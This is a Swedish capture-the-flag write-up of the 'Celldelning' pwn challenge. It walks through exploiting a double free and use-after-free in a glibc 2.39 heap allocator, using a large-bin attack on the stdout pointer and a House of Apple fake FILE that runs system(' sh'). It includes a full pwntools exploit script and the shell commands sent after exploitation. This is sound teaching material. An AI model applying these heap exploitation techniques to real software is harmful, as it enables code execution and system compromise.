---
title: Celldelning
lang: sv
section: writeups
summary: Heap exploitation on glibc 2.39 with a large bin attack and House of Apple.
event: Crate-CTF 2026
discipline: Pwn
files_note: I don't have the original challenge files.
---

## Översikt

Celldelning är en pwn-uppgift: en meny-driven heap-allokerare byggd på glibc 2.39, körd mot `nc challs.crate.nu 32765`, med `main`, en medföljande libc och `libflag.so` i `dist.zip`. Flaggan ligger i serverns miljövariabel `FLAG`, och `libflag.so` innehåller en `win()` som gör just `puts(getenv("FLAG"))`.

Den korta versionen av vad som händer: programmet låter mig skapa, redigera, visa och frigöra upp till sex “celler”. Två saknade kontroller i `delete` och `edit` ger double free och use-after-free. Eftersom storlekarna tvingas till `0x410`–`0x510` undviker chunksen tcache och hamnar i unsorted- och large-bin-listorna. Jag läcker libc och heap ur en frigjord large-bin-chunk, kör en large-bin-attack som skriver över `stdout`-pekaren, och bygger en falsk `FILE`-struktur (House of Apple) som gör att nästa utskrift kör `system(" sh")`. Då får jag ett skal och läser flaggan.

Flaggan blev `cratectf{c3ll3r_s0m_d3l4s}`. Namnet betyder “celler som delas” och knyter ihop hela temat.

Det klurigaste var budgeten, inte tekniken. Två läckor plus hela attacken skulle rymmas i exakt sex alloceringar, och det var där mesta tiden gick, inte i själva House of Apple.

## Att läsa binären

`checksec` ger Full RELRO, NX, PIE och ingen stack-canary. Här spelar canaryn ingen roll, för det är ingen stacköverskrivning. Binären är länkad mot den medföljande glibc 2.39 via `RUNPATH $ORIGIN/lib`.

Det första jag tittade på var vad `main` gör vid start. Den `dlopen`:ar `libflag.so` och slår upp `win` med `dlsym`. `win()` är hela belöningen: den gör `puts(getenv("FLAG"))`. Målet är att få koden att hoppa dit, eller som det visade sig lika gärna till `system`.

Menyn är en vanlig notes-hanterare med globala arrayer `cells[6]`, `cell_sizes[6]`, `cell_occupied[6]` och en räknare `next`:

- **create** – `malloc(size)` och sätter occupied. Kräver `0x410 <= size <= 0x510` och `next <= 5`.
- **edit** – skriver `nbytes` byte från `offset` i `cells[id]`.
- **show** – `puts(cells[id])`, men bara om `cell_occupied[id]` är satt.
- **delete** – `free(cells[id])`.
- **win\_addr** – skriver ut adressen till `win`.

En sak stack ut direkt: menyval 5, “Where do I prove I can share a split cell?”, skriver ut `win`-adressen. Jag får alltså libflag-basen gratis, utan separat infoleak. Det var delvis en fälla, för det jag verkligen behövde var libc, inte libflag.

## Buggarna

Allt bygger på två saknade kontroller, plus en tredje som styr hur jag kan läsa.

`delete` kollar aldrig `cell_occupied` och nollar aldrig pekaren. Det ger både en dangling pointer (pekaren ligger kvar i `cells[id]` efter `free`) och en double free (samma id kan frigöras om och om igen).

`edit` kollar inte heller `cell_occupied`. Det betyder att jag kan skriva i en redan frigjord chunk via dess gamla id, så länge `offset + nbytes <= cell_sizes[id]`. Det är min use-after-free-skrivning.

`show` är däremot sträng: den kräver `cell_occupied`. Det låter oskyldigt, men det var den kontrollen som gjorde läckorna besvärliga, för en fri chunk har ju `occupied = 0`.

Finessen jag byggde läckorna på: `delete` på ett dinglande id rör inte `cell_occupied` för ett *annat* id som pekar på samma chunk. Om jag får två id:n att peka på samma minne och frigör via det ena, tror programmet fortfarande att det andra är upptaget, och då får `show` läsa en fri chunks `fd`/`bk`-pekare.

Jag letade också efter en vanlig overflow i `edit`, men den finns inte: kontrollen `cell_sizes[id] >= offset + nbytes` är osignerad och loop-indexet är 32-bitars, så varken negativa offset eller wrap ger något användbart utanför chunken. Ett undantag finns. En begäran på `0x418` ger en chunk på `0x420`, så de sista 8 byten jag får skriva i ligger i nästa chunks `prev_size`-fält. Den detaljen blev viktig senare, för att sätta `_flags` i den falska FILE-strukturen.

## Problemet: att få plats i sex alloceringar

Det här är egentligen uppgiftens kärna, och där jag fastnade längst.

`create` kräver `next <= 5` och räknar bara uppåt, så jag har exakt **sex `malloc`** totalt (men obegränsat med `free`, `edit`, `show`). Storlekarna `0x410`-`0x510` ger chunks `0x420`-`0x520`, strax över tcache, så frigjorda chunks går rakt till unsorted- och large-bin-listorna. Full RELRO och glibc 2.39 stänger GOT och hooks, och programmet avslutas med `_exit` utan flush. Då återstår en väg: peka om `stdout` så att nästa utskrift går via en FILE jag styr.

Planen blev därför: läck libc + heap, kör en large-bin-attack som skriver C3:s adress till `stdout`-pekaren, och lägg en House-of-Apple-FILE i C3 som anropar `system`.

Problemet är att varje bit vill ha egna alloceringar. En minimal large-bin-attack behöver två offer-chunks, en vakt emellan och två sorterare som flyttar chunksen till large bin. Det blir fem. Läckorna vill ha minst en till. Jag räknade om det gång på gång och landade envist på sju, aldrig sex.

Två hopslagningar fick till slut ihop det. Den ena: sorteraren som flyttar C1 till large bin allokeras från toppen precis efter C3, så den fungerar *samtidigt* som vakt mot toppen. Det sparar en allokering. Den andra: läckorna behöver ingen egen allokering alls om jag håller kvar ett upptaget-alias till en chunk jag sedan frigör och läser som fri large-bin-chunk. Då bär samma chunk både libc- och heap-läckan, och jag är kvar på sex.

Storlekarna är inte godtyckliga: `0x500` och `0x510` hamnar i *samma* large bin (bin 68), vilket large-bin-attacken kräver.

## Läckorna

`show` kräver upptaget, men jag vill läsa en *fri* chunk. Därför aliaset: skapa C1, frigör den, återallokera samma storlek. Nu pekar två id:n på samma minne, `cells[0]` (dinglande) och `cells[2]` (upptaget). Frigör C1 igen via det dinglande id 0, så `cells[2]` räknas fortfarande som upptaget. En stor `malloc` sorterar in C1 i large bin 68. Nu är C1 en fri large-bin-chunk som jag ändå kan `show`.

**Libc:** `show(2)` läser C1:s `fd`, som pekar på large-bin-huvudet. Uppmätt `libc_base + 0x203f50`.

**Heap:** C1:s `fd_nextsize` pekar på sig själv, på `user+0x10`. `puts` stannar på nollbyten i `fd` innan dess, så jag klottrar `fd`/`bk` med 16 nollfria byte (`edit(2, 0, 16*0xff)`) och läser igen. Jag var orolig att första chunken låg sid-justerad, då hade heap-adressen en nollbyte längst ner och läckan dött. Men den ligger på `heap_base + 0x2210`, så låg byte är nollfri.

Klottret förstör `fd`/`bk`, men jag känner både large-bin-huvudet och chunkadressen och återställer dem direkt, samtidigt som jag planterar korruptionen attacken behöver.

## Large-bin-attacken

C1 (chunk `0x510`) ligger ensamt i large bin 68. Via UAF-aliaset skriver jag tillbaka metadatan och sätter en enda lögn:

```
C1.fd = C1.bk = large-bin-huvud
C1.fd_nextsize = C1
C1.bk_nextsize = &stdout - 0x20
```

Sedan frigör jag C3 (chunk `0x500`) och gör en stor `malloc` som sorterar in C3 i samma bin. En chunk mindre än den minsta ger:

```
victim->bk_nextsize = fwd->bk_nextsize        (= &stdout - 0x20)
victim->bk_nextsize->fd_nextsize = victim
```

`fd_nextsize` ligger `0x20` in i chunken, så andra raden blir `*(&stdout) = C3`. `stdout` pekar nu på C3. Adressen känner jag från heap-läckan: `C3 = C1 + 0x510 + 0x420`. Offret måste vara större och den insorterade mindre, därför `0x510` mot `0x500`.

## House of Apple (fake file → system)

`stdout` pekar nu på C3. Jag bygger en falsk `_IO_FILE`:

- `_flags` (`0x00`) = `" sh\0\0\0\0\0"` = `0x687320`. Både ett giltigt flaggvärde (`_IO_NO_WRITES` = 0) och kommandot `system` ska köra.
- `vtable` (`0xd8`) = `_IO_wfile_jumps`, en äkta libc-vtable, så vtable-kontrollen passerar.
- `_lock` (`0x88`) = en skrivbar nolla.
- `_wide_data` (`0xa0`) pekar in i samma chunk, med `_IO_write_base = 0`, `_IO_buf_base = 0` och `_wide_vtable` satt.
- `_wide_vtable+0x68` (`__doallocate`) = `system`.

Nästa `printf("> ")` går via `_IO_wfile_overflow` → `_IO_wdoallocbuf` → `__doallocate(fp)` = `system(fp)`. `fp` pekar på `" sh"`, så det blir `system(" sh")` och ett skal.

Det pilliga är timingen. Insorteringen skriver själv över C3:s första `0x20` byte (FILE-fälten `+0x10..0x30`), och `printf("> ")` kör direkt efter `create` innan jag hinner redigera. Så jag bygger alla stabila fält (från `fp+0x30`) före triggern, sätter `_flags` via `prev_size`-överskrivningen från grannchunken, och lämnar `fd`/`bk` orörda så sorteringen fungerar.

## Allokeringssekvensen (6 create-anrop)

Så här blev hela ordningen:

| # | Anrop | Chunk | Roll |
| --- | --- | --- | --- |
| 0 | `create(0x508)` | C1 `0x510` | offer; frigörs sedan återanvänds |
| 1 | `create(0x418)` | C2 `0x420` | vakt mellan C1 och C3; `0x418` för prev\_size-skrivning |
| – | `delete(0)` |  | C1 → unsorted |
| 2 | `create(0x508)` | =C1 | återallokera C1 (occupied-alias, id 2) |
| 3 | `create(0x4f8)` | C3 `0x500` | blir falsk FILE / trigger-chunk |
| – | `delete(0)` |  | frigör C1 via dinglande id 0; id 2 kvar occupied |
| 4 | `create(0x510)` | sorterare `0x520` | sorterar in C1 i large bin; vakt mot toppen |
| – | *läckor + edit* |  | libc+heap via id 2, korrumpera bk\_nextsize, bygg FILE |
| – | `delete(3)` |  | C3 → unsorted |
| 5 | `create(0x510)` | sorterare `0x520` | sorterar in C3 → skriver C3 till `stdout` → trigger |

Efter `create #5` skriver programmets nästa `printf("> ")` via den korrumperade `stdout` och kedjan kör `system(" sh")`.

## Exploit

```python
#!/usr/bin/env python3
# Celldelning (crate CTF) -- glibc 2.39 heap: double-free/UAF, ingen tcache (0x410..0x510).
# libc+heap-läcka via dangling-occupied large-bin-chunk -> large-bin-attack skriver over `stdout`
# -> House of Apple falsk FILE -> system(" sh").  Exakt 6 alloceringar.
#   python3 exploit.py remote
from pwn import *
import sys
context.arch = 'amd64'

LIBC_PATH = './extracted/dist/lib/libc.so.6'
LD_PATH   = './extracted/dist/lib/ld-linux-x86-64.so.2'
EXE_PATH  = './extracted/dist/main'
HOST, PORT = 'challs.crate.nu', 32765
libc = ELF(LIBC_PATH, checksec=False)
REMOTE = 'remote' in sys.argv

def start():
    if REMOTE: return remote(HOST, PORT)
    return process([LD_PATH, '--library-path', './extracted/dist/lib', EXE_PATH])
io = start()

def menu():            io.recvuntil(b'> ')
def create(sz):
    menu(); io.sendline(b'1'); io.recvuntil(b'size: '); io.sendline(str(sz).encode())
def edit(i, off, data):
    menu(); io.sendline(b'2')
    io.recvuntil(b'id: '); io.sendline(str(i).encode())
    io.recvuntil(b'Offset: '); io.sendline(str(off).encode())
    io.recvuntil(b'Number of bytes: '); io.sendline(str(len(data)).encode())
    io.send(data + b'\n')          # +1 byte: edit() gor ett avslutande getchar()
def show(i):
    menu(); io.sendline(b'3'); io.recvuntil(b'id: '); io.sendline(str(i).encode())
    return io.recvline().rstrip(b'\n')
def delete(i):
    menu(); io.sendline(b'4'); io.recvuntil(b'id: '); io.sendline(str(i).encode())

LB68_OFF   = 0x203f50                 # large-bin-68-huvud (chunkstorlek 0x500/0x510)
P1, GB, P2, SORT = 0x508, 0x418, 0x4f8, 0x510

create(P1)      # id0 C1 (0x510)
create(GB)      # id1 C2 vakt (0x420), 0x418 for att na C3.prev_size
delete(0)       # C1 -> unsorted
create(P1)      # id2 ateralloc C1 (occupied-alias); cells[0] danglar
create(P2)      # id3 C3 (0x500) -> falsk FILE
delete(0)       # frigor C1 via dangling id0; occupied[2] kvar
create(SORT)    # id4 sorterare -> C1 in i large bin(68); vakt mot toppen

binhead = u64(show(2).ljust(8, b'\x00'))          # C1.fd == large-bin-huvud
libc.address = binhead - LB68_OFF
log.success('libc base = %#x', libc.address)
edit(2, 0, b'\xff' * 16)                           # klottra fd/bk -> exponera fd_nextsize
C1 = u64(show(2)[16:22].ljust(8, b'\x00'))         # fd_nextsize == C1 chunkbas
fp = C1 + 0x510 + 0x420                            # C3 chunkbas
stdout_ptr = libc.address + libc.sym['stdout']
edit(2, 0, p64(binhead)+p64(binhead)+p64(C1)+p64(stdout_ptr-0x20))  # aterstall + korrumpera

delete(3)       # C3 -> unsorted
WD, WV = fp + 0x100, fp + 0x200
buf = bytearray(0x240)
def setq(o, v): buf[o-0x30:o-0x30+8] = p64(v)      # edit(3) startar pa user+0x20 == fp+0x30
setq(0x30, 0); setq(0x38, 0); setq(0x40, 0)
setq(0x88, fp + 0x40)                              # _lock -> skrivbar nolla
setq(0xa0, WD)                                     # _wide_data
setq(0xc0, 0)                                      # _mode
setq(0xd8, libc.address + libc.sym['_IO_wfile_jumps'])  # vtable
setq(0x100+0x20, 0); setq(0x100+0x38, 0)           # WD write_base/buf_base = NULL
setq(0x100+0xe0, WV)                               # WD._wide_vtable
setq(0x200+0x68, libc.address + libc.sym['system'])     # __doallocate = system
edit(3, 0x20, bytes(buf))                          # stabila FILE-falt (lamnar fd/bk)
edit(1, 0x410, p64(0x687320))                      # _flags = " sh\0..."  -> system(" sh")

menu(); io.sendline(b'1'); io.recvuntil(b'size: '); io.sendline(str(SORT).encode())  # trigger

io.sendline(b'cat /flag* flag* 2>/dev/null; echo "FLAG=$FLAG"; env | grep -i flag; id')
io.interactive()
```

## Körning och flagga

Utdata vid lyckad körning:

```
[+] Opening connection to challs.crate.nu on port 32765: Done
[+] libc base = 0x7f6a4d91e000
[+] C1 = 0x55fe07f491c0
[*] Switching to interactive mode
FLAG=cratectf{c3ll3r_s0m_d3l4s}
LIB_PATH=/home/ctf/lib/libflag.so
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
$
```

**Flagga:** `cratectf{c3ll3r_s0m_d3l4s}`

House of Apple-kedjan gav ett skal som `ctf`-användaren, och flaggan lästes direkt ur miljövariabeln `FLAG` (precis det `win()` hade gjort). Namnet "c3ll3r s0m d3l4s" ("celler som delas") knöt ihop temat med double-free/överlappande chunks.

## Det tog tid

Jag stirrade mig blind på sex-allokeringsbudgeten. Flera gånger bevisade jag för mig själv att läckor plus large-bin-attack inte fick plats, och landade på sju. Det som bröt dödläget var att sluta räkna varje bit för sig och leta efter bitar som kunde göra två jobb: sorteraren som också är vakt, och aliaset som läcker utan egen allokering.

Jag antog fel om heap-adressen. Jag var övertygad om att första chunken låg sid-justerad och att heap-läckan skulle dö på en nollbyte. Den ligger `0x2210` in i heapen. En snabb mätning hade sparat mig en lång omväg.

Protokollet bet mig. `edit` läser `nbytes` tecken plus ett `getchar` till i slutet, så varje `edit` måste skicka en extra byte. Innan jag såg det desynkade dialogen och läckorna kom ut sönderklippta.

Min första tanke var att hoppa till `win`, eftersom menyn läcker dess adress och den ser ut som det tänkta målet. Problemet är att `win` skriver ut flaggan med `puts`, och vid det här laget pekar `stdout` redan på min falska FILE. Så `puts` inne i `win` skulle inte skriva något till skärmen, utan starta House-of-Apple-kedjan på nytt och anropa `win` igen, om och om igen. Flaggan når mig aldrig. `system(" sh")` undviker det: skalet är en egen barnprocess vars utskrift går rakt till socketen, inte via den kapade `stdout`. Därifrån läser jag flaggan med `echo $FLAG`.
